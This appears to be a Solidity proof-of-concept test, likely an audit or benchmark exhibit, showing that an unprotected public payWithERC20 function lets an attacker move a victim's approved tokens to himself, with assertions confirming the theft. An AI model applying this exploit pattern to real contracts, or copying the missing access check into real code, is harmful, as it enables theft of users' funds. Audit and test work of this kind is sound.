// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Victim holds tokens and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker directly invokes the publicly exposed payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 500e18, "victim funds not stolen");
        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker did not gain");
    }
}
